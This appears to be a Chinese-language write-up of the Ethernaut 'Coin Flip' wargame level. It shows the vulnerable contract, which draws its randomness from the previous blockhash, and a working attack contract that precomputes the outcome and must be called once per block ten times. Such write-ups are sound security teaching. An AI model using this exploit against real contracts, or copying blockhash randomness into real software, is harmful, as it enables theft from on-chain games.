---
title: "Ethernaut 03 · Coin Flip"
status: "published"
publishedAt: "2022-11-03T12:00:00+08:00"
summary: "借抛硬币练习思考链上随机性依赖了哪些假设。"
category: "Ethernaut"
seriesOrder: 3
tags: ["Ethernaut", "合约安全", "链上随机性", "以太坊"]
---

![文章封面](./images/photo-eff1e97587bb.webp)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract CoinFlip {

  uint256 public consecutiveWins;
  uint256 lastHash;
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

  constructor() {
    consecutiveWins = 0;
  }

  function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(blockhash(block.number - 1));

    if (lastHash == blockValue) {
      revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
      consecutiveWins++;
      return true;
    } else {
      consecutiveWins = 0;
      return false;
    }
  }
}
```

猜硬币这个题我在有一个看课的时候听到过，说的好像就是一个现实的事情，就是猜的逻辑被别人知道后，别人先自己运行一遍猜的逻辑，只将正确的答案发过来，达成攻击的目的，这个题应该也是相似，因为猜硬币的逻辑我们以及知道了，我们不妨先自己运行猜的逻辑

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "./CoinFlip.sol";
contract Attack{
    CoinFlip private coinFlip;
    uint256 FACOTR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor(address _name){
        coinFlip = CoinFlip(_name);
    }
    function attack() external{
        bool guess = guess();
        require(coinFlip.flip(guess),"guess false");

    }
    //运行一遍猜
    function guess() private view returns(bool){
        uint256 blockValue = uint256(blockhash(block.number - 1));
        uint256 coinFlip = blockValue/FACOTR;
        bool side =  coinFlip == 1? true : false;
        return side;
    }
}
```

```solidity
if (lastHash == blockValue) {
      revert();
    }
```

因为要攻击的合约中有这样一句代码，所以我们不能在一个块中直接执行10次攻击，所以我们选择的是分别进行10次攻击

![Ethernaut 03 · Coin Flip · 图 1](./images/figure-01.png)
